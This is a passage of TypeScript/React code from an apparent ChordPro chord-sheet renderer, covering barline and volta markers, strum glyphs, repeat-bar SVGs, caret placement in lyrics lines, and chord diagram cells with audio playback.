        <span className="grid-volta__label">{label}</span>
      </span>
    );
  };

  // Compose an `aria-label` for a barline host. When a volta
  // overlay is attached, append the ending list so screen
  // readers announce the combined musical meaning instead of
  // only the barline kind.
  const barlineAriaLabel = (base: string, voltas: number[] | undefined): string => {
    if (!voltas || voltas.length === 0) return base;
    const endingLabel = voltas.map((n) => `${n} ending`).join(' and ');
    return `${base}, ${endingLabel}`;
  };

  const renderMarker = (m: Marker, idx: number): JSX.Element => {
    switch (m.kind) {
      case 'repeat-start':
        return (
          <span
            key={idx}
            className="grid-barline grid-barline--repeat-start"
            aria-label={barlineAriaLabel('repeat start', m.voltas)}
          >
            <span className="grid-barline__line grid-barline__line--thick" />
            <span className="grid-barline__line" />
            <span className="grid-barline__dots">
              <span />
              <span />
            </span>
            {renderVoltaOverlay(m.voltas ?? [])}
          </span>
        );
      case 'repeat-end':
        return (
          <span
            key={idx}
            className="grid-barline grid-barline--repeat-end"
            aria-label={barlineAriaLabel('repeat end', m.voltas)}
          >
            <span className="grid-barline__dots">
              <span />
              <span />
            </span>
            <span className="grid-barline__line" />
            <span className="grid-barline__line grid-barline__line--thick" />
            {renderVoltaOverlay(m.voltas ?? [])}
          </span>
        );
      case 'repeat-both':
        // Combined end + start: dots on both sides of a
        // thick-line pair. Reads as a single glyph in
        // standard music notation.
        return (
          <span
            key={idx}
            className="grid-barline grid-barline--repeat-both"
            aria-label={barlineAriaLabel('repeat end and start', m.voltas)}
          >
            <span className="grid-barline__dots">
              <span />
              <span />
            </span>
            <span className="grid-barline__line grid-barline__line--thick" />
            <span className="grid-barline__line grid-barline__line--thick" />
            <span className="grid-barline__dots">
              <span />
              <span />
            </span>
            {renderVoltaOverlay(m.voltas ?? [])}
          </span>
        );
      case 'double': {
        const hasOverlay = m.voltas !== undefined && m.voltas.length > 0;
        return (
          <span
            key={idx}
            className="grid-barline grid-barline--double"
            aria-label={hasOverlay ? barlineAriaLabel('double barline', m.voltas) : undefined}
            aria-hidden={hasOverlay ? undefined : true}
          >
            <span className="grid-barline__line" />
            <span className="grid-barline__line" />
            {renderVoltaOverlay(m.voltas ?? [])}
          </span>
        );
      }
      case 'final':
        return (
          <span
            key={idx}
            className="grid-barline grid-barline--final"
            aria-label={barlineAriaLabel('final barline', m.voltas)}
          >
            <span className="grid-barline__line" />
            <span className="grid-barline__line grid-barline__line--thick" />
            {renderVoltaOverlay(m.voltas ?? [])}
          </span>
        );
      case 'volta':
        return (
          <span key={idx} className="grid-volta" aria-label={`${m.ending} ending`}>
            <span className="grid-volta__bracket">
              <span className="grid-volta__label">{m.ending}.</span>
            </span>
            <span className="grid-barline__line" />
          </span>
        );
      case 'barline': {
        const hasOverlay = m.voltas !== undefined && m.voltas.length > 0;
        return (
          <span
            key={idx}
            className="grid-barline"
            aria-label={hasOverlay ? barlineAriaLabel('barline', m.voltas) : undefined}
            aria-hidden={hasOverlay ? undefined : true}
          >
            {renderVoltaOverlay(m.voltas ?? [])}
          </span>
        );
      }
    }
  };

  // Render the contents of a single beat slot (chord-row or
  // strum-row variant) inside a `.grid-beat` cell.
  const renderBeat = (slot: BeatSlot, idx: number): JSX.Element => {
    switch (slot.kind) {
      case 'chord':
        if (slot.names.length === 1) {
          return (
            <span key={idx} className="grid-beat">
              <span className="grid-chord" style={chordStyle ?? undefined}>
                {typesetChordName(slot.names[0]!)}
              </span>
            </span>
          );
        }
        // Multi-chord cell (`C~G` etc.): chords separated by a
        // thin glyph so the reader still sees them as one
        // beat-slot worth of harmonic content.
        return (
          <span key={idx} className="grid-beat grid-beat--multi">
            {slot.names.map((name, ni) => (
              <Fragment key={ni}>
                {ni > 0 ? (
                  <span className="grid-chord__sep" aria-hidden="true">
                    ~
                  </span>
                ) : null}
                <span className="grid-chord" style={chordStyle ?? undefined}>
                  {name.length > 0 ? typesetChordName(name) : ''}
                </span>
              </Fragment>
            ))}
          </span>
        );
      case 'strum': {
        // Split compound `~`-separated tokens (`dn~up`, `d+~u+`,
        // `~ux`) into elementary parts and render each part as
        // its own glyph. A leading empty segment from a leading
        // `~` (e.g. `~up`) marks the whole compound as
        // anticipated. The combined token still renders as a
        // single beat slot, but each component reads as a
        // discrete arrow.
        // Split on `~`, drop the leading empty marker (the
        // anticipation prefix has its own glyph), and filter
        // any remaining empty segments so a malformed source
        // like `dn~~up` does not render zero-content
        // separator beads (`↓··↑`).
        const parts = slot.raw.split('~');
        const anticipated = parts[0] === '';
        const tokens = (anticipated ? parts.slice(1) : parts).filter(
          (p) => p.length > 0,
        );
        return (
          <span key={idx} className={`grid-beat grid-strum ${strumClassFor(slot.raw)}`}>
            <span className="grid-strum__glyph" aria-hidden="true">
              {anticipated ? <span className="grid-strum__antic">~</span> : null}
              {tokens.map((part, pi) => (
                <Fragment key={pi}>
                  {pi > 0 ? (
                    <span className="grid-strum__sep" aria-hidden="true">·</span>
                  ) : null}
                  <span className={`grid-strum__part ${strumClassFor(part)}`}>
                    {strumGlyphFor(part)}
                  </span>
                </Fragment>
              ))}
            </span>
            <span className="sr-only">{slot.raw}</span>
          </span>
        );
      }
      case 'continuation':
        return <span key={idx} className="grid-beat" />;
      case 'percent1':
        return (
          <span key={idx} className="grid-beat grid-beat--percent1" aria-label="repeat previous bar">
            <RepeatBarGlyph bars={1} />
          </span>
        );
      case 'percent2':
        // Reached when the expansion pass declined to rewrite
        // a `%%` beat — there was no prior bar to repeat, no
        // following bar to inject the second `%` into, or the
        // following bar already carried musical content. The
        // 2-bar repeat glyph is the best available
        // representation of the source intent in those cases
        // (better than silently downgrading to a single-bar
        // `%` that would misstate the engraving).
        return (
          <span key={idx} className="grid-beat grid-beat--percent2" aria-label="repeat previous two bars">
            <RepeatBarGlyph bars={2} />
          </span>
        );
    }
  };

  // Render row label / trailing comment text (whitespace stripped,
  // tokens rejoined with single spaces). The label / comment
  // bucket can contain stray spaces, dots, cells — preserve them
  // joined as text.
  const renderLabel = (toks: GridToken[]): string =>
    toks
      .map((t) => {
        if (t.kind === 'space') return ' ';
        if (t.kind === 'cell') return t.names.join('~');
        if (t.kind === 'continuation') return '.';
        if (t.kind === 'percent1') return '%';
        if (t.kind === 'percent2') return '%%';
        return '';
      })
      .join('')
      .trim();
  const labelText = renderLabel(labelTokens);
  const commentText = renderLabel(commentTokens);

  // Render any single cell — a bar (with its beat slots) or a
  // marker (barline, volta, repeat). Extracted so the leading,
  // trailing, and body cells all go through the same path.
  const renderCell = (cell: Cell, idx: number): JSX.Element => {
    if (cell.kind === 'bar') {
      // Each bar lays out one beat slot per source token
      // (`cell` or `.`). The bar width is split equally between
      // slots so a `G . C .` bar puts G under beat 1 and C
      // under beat 3 — matching standard chord-chart engraving
      // where the chord prints over the beat it starts on. A
      // pure `G . . .` bar anchors G in slot 1 and leaves the
      // rest empty (the chord continues to ring).
      const beats = cell.beats.length > 0 ? cell.beats : [{ kind: 'continuation' as const }];
      // `%` repeat cells centre in the bar (not pinned to the
      // beat-1 flex slot) — engraving convention. `%%` is
      // pre-expanded into `%` here + `%` in the next bar.
      const hasPercent1 = beats.some((b) => b.kind === 'percent1');
      const barClass = hasPercent1
        ? 'grid-bar grid-bar--percent1-center'
        : 'grid-bar';
      return (
        <span key={idx} className={barClass} data-beats={beats.length}>
          {cell.noChord ? (
            <span className="grid-no-chord" aria-label="no chord">
              N.C.
            </span>
          ) : (
            beats.map((b, bi) => renderBeat(b, bi))
          )}
        </span>
      );
    }
    return renderMarker(cell, idx);
  };

  // Estimated visual width (in `em` units, relative to the grid
  // font size) of each barline kind's rendered glyph. Used to
  // size the body's barline column slots uniformly across the
  // section so every same-bar-count row has identical bar X
  // positions even when its intermediate barlines mix kinds.
  // Exhaustive on the closed `BarlineKind` set — adding a new
  // kind to the union fails the build here without a width,
  // so a regression cannot silently fall back to the bare-line
  // default and produce too-narrow slots that overlap chords.
  const widthForBarlineKind = (kind: BarlineKind): number => {
    switch (kind) {
      case 'repeat-both':
        return 1.7;
      case 'repeat-start':
      case 'repeat-end':
        return 1.2;
      case 'final':
        return 0.6;
      case 'double':
        return 0.5;
      case 'barline':
        return 0.3;
    }
  };
  // Standalone volta cell width — its glyph is just the
  // bracket leg above the row's lead position, so its
  // intrinsic body-slot width is the same as a bare `|`.
  const STANDALONE_VOLTA_EM = 0.3;
  // Maximum barline-glyph width across this row's cells — used
  // as a per-line floor when computing the section-wide slot
  // width in flushSection.
  const maxBarlineEm = cells.reduce((max, c) => {
    if (c.kind === 'bar') return max;
    if (c.kind === 'volta') return Math.max(max, STANDALONE_VOLTA_EM);
    return Math.max(max, widthForBarlineKind(c.kind));
  }, 0.3);

  // Slice the cells stream into three buckets so the row can
  // place them in fixed section-level subgrid columns: the
  // FIRST cell (always a marker — `bodyTokens` starts with a
  // barline-kind token) becomes the row's leading-barline
  // slot; the LAST cell (a marker, when there is more than one
  // cell) becomes the trailing-barline slot; everything in
  // between becomes the body. The section grid pins lead and
  // trail to their own columns so all rows' leading edges line
  // up at the section's left margin and trailing edges line up
  // at the section's right margin — independent of how many
  // bars each row contains.
  const leadCell = cells.length > 0 && cells[0]!.kind !== 'bar' ? cells[0]! : null;
  const trailCell =
    cells.length > 1 && cells[cells.length - 1]!.kind !== 'bar'
      ? cells[cells.length - 1]!
      : null;
  const bodyStart = leadCell ? 1 : 0;
  const bodyEnd = trailCell ? cells.length - 1 : cells.length;
  const bodyCells = cells.slice(bodyStart, bodyEnd);

  // Body grid template: one column per body cell, in source
  // order. Bar cells get `1fr` (they share remaining body
  // width equally); marker cells (barlines, voltas) get the
  // section-wide uniform `--cs-grid-barline-slot` width. We
  // CANNOT assume strict bar/marker alternation — sources
  // like `… :| |2 …` legitimately put two consecutive
  // markers in the body (a repeat-end immediately followed
  // by a volta-2 bracket). Building the template from the
  // actual cell sequence keeps the column count in sync with
  // the rendered children regardless of how the markers
  // cluster. Empty bodies fall back to `auto`.
  const bodyTemplate =
    bodyCells.length > 0
      ? bodyCells
          .map((c) => (c.kind === 'bar' ? '1fr' : 'var(--cs-grid-barline-slot, 1em)'))
          .join(' ')
      : 'auto';

  return (
    <div
      key={key}
      className={isStrumRow ? 'grid-line grid-line--strum' : 'grid-line'}
      style={lineStyle ?? undefined}
      data-label-text={labelText}
      data-comment-text={commentText}
      data-max-barline-em={maxBarlineEm}
    >
      {/* Label gutter — sized to the SECTION's longest label
          via `::before` pseudo + `--cs-grid-label-max-text` var
          set in flushSection. Empty rows still occupy the
          column so bar-start positions align. */}
      <span
        className="grid-row__label"
        aria-hidden={labelText.length === 0 ? true : undefined}
      >
        <span className="grid-row__label__text">{labelText}</span>
      </span>
      {/* Leading barline cell — section subgrid col 2. The
          `data-barline-type` attribute drives a per-type
          `justify-self` rule in CSS so each glyph anchors at
          the conventionally correct edge of its column slot:
          `|:` (repeat-start), `||` (double), `|` (single) anchor
          LEFT; `:|` (repeat-end), `|.` (final) anchor RIGHT;
          `:|:` (repeat-both) anchors CENTER. Volta brackets
          fall through to the default left anchor. */}
      <span
        className="grid-row__lead"
        data-barline-type={leadCell?.kind}
      >
        {leadCell ? renderCell(leadCell, -1) : null}
      </span>
      {/* Body — intermediate barlines + bars. Laid out as a
          per-row CSS grid alternating `1fr` bar columns and
          `var(--cs-grid-barline-slot)` barline columns. The
          slot variable is published by the section so every
          row uses the same barline-column width; combined
          with the section subgrid sharing a single `1fr` body
          column across all rows, same-bar-count rows end up
          with identical bar widths AND identical barline X
          positions. Each barline element then uses per-type
          `justify-self` to land its glyph's logical anchor
          (left edge / center / right edge) on the column's
          edge per the engraving convention. */}
      <span
        className="grid-line__body"
        style={{ gridTemplateColumns: bodyTemplate }}
      >
        {bodyCells.map((cell, idx) => renderCell(cell, idx))}
      </span>
      {/* Trailing barline cell — section subgrid col 4. Per-type
          alignment via `data-barline-type` mirrors the lead cell:
          types whose visual "barline position" sits at the right
          edge of the glyph (`|.`, `:|`, `||` at row end) anchor
          RIGHT; `|:` (rarely used as a trailing barline but
          handled for completeness) anchors LEFT; `:|:` anchors
          CENTER. */}
      <span
        className="grid-row__trail"
        data-barline-type={trailCell?.kind}
      >
        {trailCell ? renderCell(trailCell, -2) : null}
      </span>
      <span
        className="grid-row__comment"
        aria-hidden={commentText.length === 0 ? true : undefined}
      >
        <span className="grid-row__comment__text">{commentText}</span>
      </span>
    </div>
  );
}

/**
 * Conventional measure-repeat glyph: a thick slash flanked by
 * two dots. One slash for `%` (repeat previous bar), two slashes
 * with a separating dot pair in the middle for `%%` (repeat
 * previous two bars). Rendered as inline SVG so the glyph is
 * crisp at every zoom level — the SMuFL code points 𝄎 / 𝄏
 * (U+1D14E / U+1D14F) lack reliable system-font coverage.
 */
function RepeatBarGlyph({ bars }: { bars: 1 | 2 }): JSX.Element {
  // Standard music-notation repeat sign: a thick slash flanked
  // by one dot upper-left and one dot lower-right. The 2-bar
  // variant adds a SECOND slash next to the first inside the
  // same dot pair (per the user's correction — it's not two
  // independent `%` signs side-by-side, just one repeat glyph
  // with more slashes). SMuFL: 𝄎 (U+1D14E) / 𝄏 (U+1D14F).
  if (bars === 2) {
    return (
      <svg
        className="grid-percent"
        viewBox="0 0 20 16"
        width="1.25em"
        height="1em"
        aria-hidden="true"
      >
        <circle cx="4" cy="5" r="1.4" fill="currentColor" />
        <line x1="2" y1="13" x2="11" y2="3" stroke="currentColor" strokeWidth="2.2" strokeLinecap="round" />
        <line x1="7" y1="13" x2="16" y2="3" stroke="currentColor" strokeWidth="2.2" strokeLinecap="round" />
        <circle cx="16" cy="11" r="1.4" fill="currentColor" />
      </svg>
    );
  }
  return (
    <svg
      className="grid-percent"
      viewBox="0 0 16 16"
      width="1em"
      height="1em"
      aria-hidden="true"
    >
      <circle cx="4" cy="5" r="1.4" fill="currentColor" />
      <line x1="2" y1="13" x2="14" y2="3" stroke="currentColor" strokeWidth="2.2" strokeLinecap="round" />
      <circle cx="12" cy="11" r="1.4" fill="currentColor" />
    </svg>
  );
}

/**
 * Map a strum token to a CSS class suffix. Spec-defined tokens
 * (`up`/`u`, `dn`/`d`, `u+`, `d+`, `ua`, `da`) map directly;
 * tilde-prefixed and dialect variants (`~dn`, `dn~up`, `~ux`,
 * `d+~u+`) inherit a `--custom` class that the renderer styles
 * as a free-form token. Always returns at least
 * `grid-strum--token`.
 */
function strumClassFor(raw: string): string {
  // Strip a leading `~` (anticipation prefix) for class-naming
  // purposes; keep the modifier as a separate class.
  const anticipated = raw.startsWith('~');
  const stripped = anticipated ? raw.slice(1) : raw;
  const base = (() => {
    if (/^(up|u)$/i.test(stripped)) return 'grid-strum--up';
    if (/^(dn|d)$/i.test(stripped)) return 'grid-strum--down';
    if (/^u\+$/i.test(stripped)) return 'grid-strum--up-accent';
    if (/^d\+$/i.test(stripped)) return 'grid-strum--down-accent';
    if (/^ua$/i.test(stripped)) return 'grid-strum--up-arpeggio';
    if (/^da$/i.test(stripped)) return 'grid-strum--down-arpeggio';
    return 'grid-strum--custom';
  })();
  return anticipated ? `${base} grid-strum--anticipated` : base;
}

/**
 * Visual glyph for an ELEMENTARY strum token (no `~`). Callers
 * are expected to have split compound tokens (`dn~up`,
 * `d+~u+`) on `~` and to handle the anticipation marker
 * separately. Spec-defined primitives get conventional arrow
 * glyphs; dialect-only primitives (`ux`, `dx`, etc.) fall back
 * to the raw text so the reader still sees the source intent.
 */
function strumGlyphFor(raw: string): string {
  if (/^(up|u)$/i.test(raw)) return '↑';
  if (/^(dn|d)$/i.test(raw)) return '↓';
  if (/^u\+$/i.test(raw)) return '↑+';
  if (/^d\+$/i.test(raw)) return '↓+';
  if (/^ua$/i.test(raw)) return '↑·';
  if (/^da$/i.test(raw)) return '↓·';
  // Dialect primitives (`ux`, `dx`, etc.) — pass through.
  return raw;
}

/**
 * Caret-marker positioning for a lyrics line. Source-column /
 * source-length is a poor proxy for the rendered position on a
 * chord-bearing lyrics line — `[Am]Hello` is 8 source characters
 * but renders as just "Hello" (5 visible characters) with "Am"
 * floating in the chord row above. A naive `column / length`
 * places the caret several characters to the RIGHT of where the
 * editor actually sits.
 *
 * Walk the segments and remap the source column to its
 * "lyrics column" (counting only characters that survive into
 * the rendered lyrics row). Returns a 0..1 ratio of
 * `lyrics_column / total_lyrics_length`. Falls back to the
 * naive source-column ratio when the line has no chords (in
 * which case the two are equivalent anyway).
 */
export function lyricsCaretRatio(
  line: ChordproLyricsLine,
  caretColumn: number,
  caretLineLength: number,
): number {
  // Total rendered-lyrics character count.
  let totalLyrics = 0;
  for (const seg of line.segments) totalLyrics += seg.text.length;
  if (totalLyrics === 0) {
    // Chord-only line (no lyrics text at all). Fall back to the
    // raw source ratio so the marker isn't pinned to the left.
    return Math.min(1, Math.max(0, caretColumn / Math.max(1, caretLineLength)));
  }
  // Reconstruct each segment's source span by simulating the
  // `[chord]text` source layout the parser consumed. The AST
  // doesn't record per-segment source offsets, so we compute
  // them assuming the canonical chord-bracket form
  // (`[name]text`). This holds for the editor's source text
  // (which is what the caret column refers to).
  let sourcePos = 0;
  let lyricsCount = 0;
  for (const seg of line.segments) {
    if (seg.chord) {
      const chordSourceLen = (seg.chord.name?.length ?? 0) + 2; // `[` + name + `]`
      const chordStart = sourcePos;
      const chordEnd = sourcePos + chordSourceLen;
      if (caretColumn >= chordStart && caretColumn < chordEnd) {
        // Caret sits inside the chord bracket — visually it
        // belongs at the lyrics column where the chord sits, i.e.
        // the START of this segment's text in the lyrics row.
        return totalLyrics === 0 ? 0 : lyricsCount / totalLyrics;
      }
      sourcePos = chordEnd;
    }
    const textStart = sourcePos;
    const textEnd = sourcePos + seg.text.length;
    if (caretColumn >= textStart && caretColumn <= textEnd) {
      const within = caretColumn - textStart;
      return (lyricsCount + within) / totalLyrics;
    }
    sourcePos = textEnd;
    lyricsCount += seg.text.length;
  }
  // Caret is past the last segment (trailing whitespace / line
  // end) — pin to the rightmost lyrics column.
  return 1;
}

/**
 * Two-lane caret placement for a chord-bearing lyrics line. A
 * chord-bearing line renders as two stacked rows per segment:
 * the upper `.chord` row (e.g. "Am") and the lower `.lyrics`
 * row (e.g. "Hello"). The editor caret sits in one or the other
 * depending on whether it's inside the source `[chord]` bracket
 * or in the lyric text — collapsing both rows into a single
 * horizontal ratio (as `lyricsCaretRatio` does) loses that
 * upper-vs-lower distinction, which is the information a singer
 * or transcriber actually wants to see in the preview.
 *
 * Returns one of:
 * - `{ row: 'chord', segmentIdx, withinRatio }` — caret inside
 *   `[Am]`; marker goes on the chord row of segment `segmentIdx`
 *   at `withinRatio` across the chord text width.
 * - `{ row: 'lyrics', segmentIdx, charOffset, segmentLength }` —
 *   caret on lyric text; the marker is inserted BETWEEN the
 *   `(charOffset-1)`-th and `charOffset`-th character spans so
 *   it sits exactly on a character boundary (no proportional-
 *   font drift onto a glyph).
 * - `{ row: 'line', lineRatio }` — chord-less line; the
 *   underlying `.chord-block` has no chord row, so the marker
 *   falls back to a single line-level horizontal position.
 *   `lineRatio` is the raw source-column / line-length ratio.
 */
export type CaretPlacement =
  | { row: 'chord'; segmentIdx: number; withinRatio: number }
  | {
      row: 'lyrics';
      segmentIdx: number;
      /**
       * 0-indexed character offset within the segment's lyric
       * text. `0` = before the first character, `text.length` =
       * after the last character. Used to position the caret
       * BETWEEN character spans precisely — the previous
       * `withinRatio` approximation drifted into the middle of
       * a character under proportional fonts.
       */
      charOffset: number;
      /** Segment's lyric text length. */
      segmentLength: number;
    }
  | { row: 'line'; lineRatio: number };

/**
 * Walk a lyrics line's segments and decide where the in-preview
 * caret marker should land — chord row, lyrics row, or
 * fallback-line. See `CaretPlacement` for the shape of the
 * answer.
 *
 * Source-column mapping mirrors `lyricsCaretRatio`: each chord
 * bracket occupies `[name].length + 2` source columns; the lyric
 * text follows immediately. Caret columns that fall past the
 * last segment pin to the right edge of the last lyric row (or
 * the chord row for chord-only lines).
 */
export function caretPlacement(
  line: ChordproLyricsLine,
  caretColumn: number,
  caretLineLength: number,
): CaretPlacement {
  const lineHasChords = line.segments.some((s) => s.chord !== null);
  if (!lineHasChords) {
    return {
      row: 'line',
      lineRatio: Math.min(1, Math.max(0, caretColumn / Math.max(1, caretLineLength))),
    };
  }
  let sourcePos = 0;
  for (let i = 0; i < line.segments.length; i++) {
    const seg = line.segments[i];
    if (seg.chord) {
      const nameLen = seg.chord.name?.length ?? 0;
      const chordSourceLen = nameLen + 2; // `[` + name + `]`
      const chordStart = sourcePos;
      const chordEnd = sourcePos + chordSourceLen;
      if (caretColumn >= chordStart && caretColumn < chordEnd) {
        // Position the marker across the rendered chord-name text
        // (not the source bracket). Caret on `[` lands at the
        // chord's left edge; on `]` lands at its right edge;
        // anywhere inside maps linearly.
        const insideBracket = Math.max(0, Math.min(nameLen, caretColumn - chordStart - 1));
        return {
          row: 'chord',
          segmentIdx: i,
          withinRatio: nameLen === 0 ? 0 : insideBracket / nameLen,
        };
      }
      sourcePos = chordEnd;
    }
    const textStart = sourcePos;
    const textEnd = sourcePos + seg.text.length;
    if (caretColumn >= textStart && caretColumn <= textEnd) {
      const within = caretColumn - textStart;
      return {
        row: 'lyrics',
        segmentIdx: i,
        charOffset: within,
        segmentLength: seg.text.length,
      };
    }
    sourcePos = textEnd;
  }
  // Past the last segment (trailing whitespace / line end).
  // Pin to the rightmost row of the last segment — prefer
  // lyrics row when present, fall back to chord row for chord-
  // only segments.
  const lastIdx = line.segments.length - 1;
  const lastSeg = line.segments[lastIdx];
  if (lastSeg && lastSeg.text.length === 0 && lastSeg.chord) {
    return { row: 'chord', segmentIdx: lastIdx, withinRatio: 1 };
  }
  return {
    row: 'lyrics',
    segmentIdx: lastIdx,
    charOffset: lastSeg?.text.length ?? 0,
    segmentLength: lastSeg?.text.length ?? 0,
  };
}

// ---- Lyrics line ---------------------------------------------------

/**
 * Identifies the chord currently selected for the click-to-focus +
 * nudge interaction (#2614). The selection is deliberately
 * decoupled from DOM focus: a nudge mutates the ChordPro source,
 * which re-parses and re-renders the line, removing and recreating
 * the chord span. Tying selection to the span's blur would drop it
 * on every nudge. Instead the selection is controlled state that
 * survives the re-render, and DOM focus is driven programmatically
 * from it.
 *
 * `nonce` is a monotonic user-action counter bumped on every
 * select / nudge. The auto-focus effect (in {@link LyricsLine})
 * re-focuses the chord span only when the nonce changes, so an
 * incidental re-render — e.g. the user typing elsewhere in the
 * document — never steals DOM focus into the preview.
 */
export interface ChordSelection {
  /** 1-indexed source line of the selected chord. */
  line: number;
  /** 0-indexed lyrics offset (lyric characters before the chord's
   * `[` bracket). */
  offset: number;
  /** Index among chords sharing `offset` on `line`, left-to-right.
   * Disambiguates stacked chords like `[A][B]word`. */
  ordinal: number;
  /** Monotonic user-action counter; see the interface doc. */
  nonce: number;
}

/**
 * Briefly flash a `.chord--ringing` class on a played chord element so
 * the tap gets visual feedback. Delegates to the shared
 * {@link pulseElement} mechanism (sister to the chord-diagram pulse) so the reduced-motion guard and the
 * animation-restart reflow live in one place.
 */
function pulseChordElement(el: HTMLElement): void {
  pulseElement(el, 'chord--ringing');
}

/**
 * Drag-and-drop + click-to-nudge context threaded to each
 * chord-bearing lyrics line. Carries the per-line source number,
 * the reposition callback the consumer wires, and the shared
 * selection state used by the nudge interaction.
 */
interface ChordRepositionContext {
  sourceLine: number;
  onChordReposition: (event: ChordRepositionEvent) => void;
  /** Click-to-focus + nudge wiring (#2614). `null` when the
   * consumer wired only drag-and-drop (`onChordReposition` without
   * selection state) — drag works, but chords are not clickable
   * toggle buttons and no nudge controls appear. `<ChordSheet>`
   * always provides this when `onChordReposition` is set. */
  nudge: {
    /** Current selection (may belong to a different line, or be
     * `null` when nothing is selected). */
    selected: ChordSelection | null;
    /** Replace the selection. `null` clears it. */
    setSelected: (next: ChordSelection | null) => void;
  } | null;
}

function renderLyricsLine(
  line: ChordproLyricsLine,
  key: number,
  fmt: FormattingState,
  lyricsOverride: CSSProperties | null = null,
  /** Caret placement for the in-preview marker. */
  caret: CaretPlacement | null = null,
  /** Chord drag-and-drop + click-to-nudge context. */
  reposition: ChordRepositionContext | null = null,
  /** Inline / hover diagram config; `null` keeps the
   * plain chord-name rendering. */
  diagrams: LyricsDiagramConfig | null = null,
  /** Chord-audio config (#2650); `null` keeps chords inert. */
  chordAudio: ChordAudioConfig | null = null,
): JSX.Element {
  return (
    <LyricsLine
      key={key}
      line={line}
      fmt={fmt}
      lyricsOverride={lyricsOverride}
      caret={caret}
      reposition={reposition}
      className="line"
      diagrams={diagrams}
      chordAudio={chordAudio}
    />
  );
}

interface LyricsLineProps {
  line: ChordproLyricsLine;
  fmt: FormattingState;
  lyricsOverride: CSSProperties | null;
  caret: CaretPlacement | null;
  reposition: ChordRepositionContext | null;
  /** Class name applied to the root `.line` div. `pushElement`
   * threads `line line--active` here when the line matches
   * `activeSourceLine`; otherwise the caller passes `"line"`. */
  className?: string;
  /** 1-indexed source line decoration applied to the root `.line`
   * div by `pushElement` for the editor↔preview caret-sync wire. */
  'data-source-line'?: number;
  /** Inline / hover diagram config. `null` / `'section'`
   * keeps the plain chord-name rendering. */
  diagrams?: LyricsDiagramConfig | null;
  /** Chord-audio config (#2650). `null` keeps chords inert. */
  chordAudio?: ChordAudioConfig | null;
}

/**
 * Inline / hover diagram config threaded to {@link LyricsLine} so the
 * chord-block renderer can show compact diagrams above the lyrics.
 * Resolved once on the walk context and passed per line.
 */
interface LyricsDiagramConfig {
  mode: DiagramsMode;
  instrument: ChordDiagramInstrument;
  orientation: ChordDiagramOrientation | undefined;
  defines: ReadonlyArray<readonly [string, string]> | undefined;
}

/**
 * Renders the chord cell above a lyric segment when diagrams are shown
 * inline / hover. A component (not a bare JSX fragment) so the
 * `useChordDiagram` hook inside `<ChordDiagram>` runs per chord — the
 * walker cannot call hooks inside its segment `.map`.
 *
 * - `inline`: the compact diagram replaces the chord name. The
 *   not-found / loading / error fallbacks are the chord-name node, so an
 *   unknown chord (or a not-yet-loaded diagram) still shows its name —
 *   the name is never lost.
 * - `hover`: the chord name stays visible and the full-size diagram is a
 *   popover revealed on hover / keyboard focus (the reveal is CSS in
 *   `styles.css`, keyed on `:hover` / `:focus` / `:focus-within`). The
 *   popover floats free of the line, so it is NOT compact — a compact
 *   SVG there renders too small to read. Only `inline` mode keeps
 *   `compact`, because there the diagram sits in the chord slot above
 *   the lyric where vertical space is tight.
 */
function ChordCell(props: {
  mode: 'inline' | 'hover';
  chord: ChordproChord;
  marker: ReactNode;
  chordStyle: CSSProperties | null;
  dragProps: Record<string, unknown> | undefined;
  instrument: ChordDiagramInstrument;
  orientation: ChordDiagramOrientation | undefined;
  defines: ReadonlyArray<readonly [string, string]> | undefined;
  /** Chord-audio config (#2686). `null` keeps the diagram cell inert. */
  chordAudio: ChordAudioConfig | null;
}): JSX.Element {
  const {
    mode,
    chord,
    marker,
    chordStyle,
    dragProps,
    instrument,
    orientation,
    defines,
    chordAudio,
  } = props;
  // The wasm voicing lookup keys on the {define} display override when
  // present, falling back to the raw chord name — the same expression
  // collectChordNames uses for the end-of-song grid. The
  // unicodeAccidentals() / renderChord formatting is NOT applied here.
  const chordName = chord.display ?? chord.name;
  const nameNode = (
    <>
      {marker}
      {renderChord(chord)}
    </>
  );

  // Chord-audio (#2686). Play the RAW chord name — `chordName` above may
  // be a `display` spelling override (e.g. `"A−"`) that the audio pitch
  // lookup cannot parse, so the diagram is looked up by `chordName` but
  // auditioned by `chord.name` (the same raw name the chord-name path
  // plays). `null` when audio is off / the chord has no name.
  const audioName = chord.name ?? '';
  const audioOn = Boolean(chordAudio?.enabled) && audioName.length > 0;

  // Diagram-voicing audio (#2736). In HOVER mode the chord NAME span owns the
  // click (the diagram is a non-interactive popover), so resolve the diagram's
  // voicing here to sound the drawn shape. In INLINE mode the compact diagram
  // IS the play target, so `<ChordDiagram>` resolves and plays its own pitches
  // — we only forward a `playPitches` channel to it below, and skip the lookup
  // here. Looked up by `chordName` (the rendered/`display` spelling) to match
  // the diagram drawn; falls back to the raw-name block voicing when the
  // diagram has no pitches (unparseable display, stale bundle).
  const hoverDiagramPitches = useChordDiagramPitches(
    chordName,
    instrument,
    undefined,
    defines,
    audioOn && mode === 'hover',
  );
  const playHoverChord = (): void => {
    if (chordAudio?.playPitches && hoverDiagramPitches && hoverDiagramPitches.length > 0) {
      chordAudio.playPitches(hoverDiagramPitches);
    } else {
      chordAudio?.play(audioName);
    }
  };

  // Stable ID required for the aria-describedby / id pairing below.
  const tooltipId = useId();

  if (mode === 'hover') {
    // In hover mode the chord NAME is the always-visible target (the
    // diagram is a hover/focus popover), so the outer span is the play
    // button when audio is on. A click anywhere inside — the name or the
    // revealed popover diagram — bubbles here and sounds the chord, so the
    // popover stays a plain `role="tooltip"` (no nested interactive). The
    // pulse uses `event.currentTarget` (this span), not the popover.
    const hoverAudioProps = audioOn
      ? {
          role: 'button' as const,
          'aria-label': `Play chord ${audioName}`,
          'data-chord': audioName,
          onClick: (e: ReactMouseEvent<HTMLSpanElement>) => {
            playHoverChord();
            pulseElement(e.currentTarget, 'chord--ringing');
          },
          onKeyDown: (e: ReactKeyboardEvent<HTMLSpanElement>) => {
            if (e.key === 'Enter' || e.key === ' ') {
              e.preventDefault();
              playHoverChord();
              pulseElement(e.currentTarget, 'chord--ringing');
            }
          },
          onAnimationEnd: (e: ReactAnimationEvent<HTMLSpanElement>) => {
            e.currentTarget.classList.remove('chord--ringing');
          },
        }
      : null;
    return (
      <span
        className={['chord', 'chord-has-diagram', audioOn && 'chord--audio']
          .filter(Boolean)
          .join(' ')}
        style={chordStyle ?? undefined}
        tabIndex={0}
        aria-describedby={tooltipId}
        {...(dragProps ?? {})}
        {...(hoverAudioProps ?? {})}
      >
        {nameNode}
        <ChordDiagram
          id={tooltipId}
          chord={chordName}
          instrument={instrument}
          orientation={orientation}
          defines={defines}
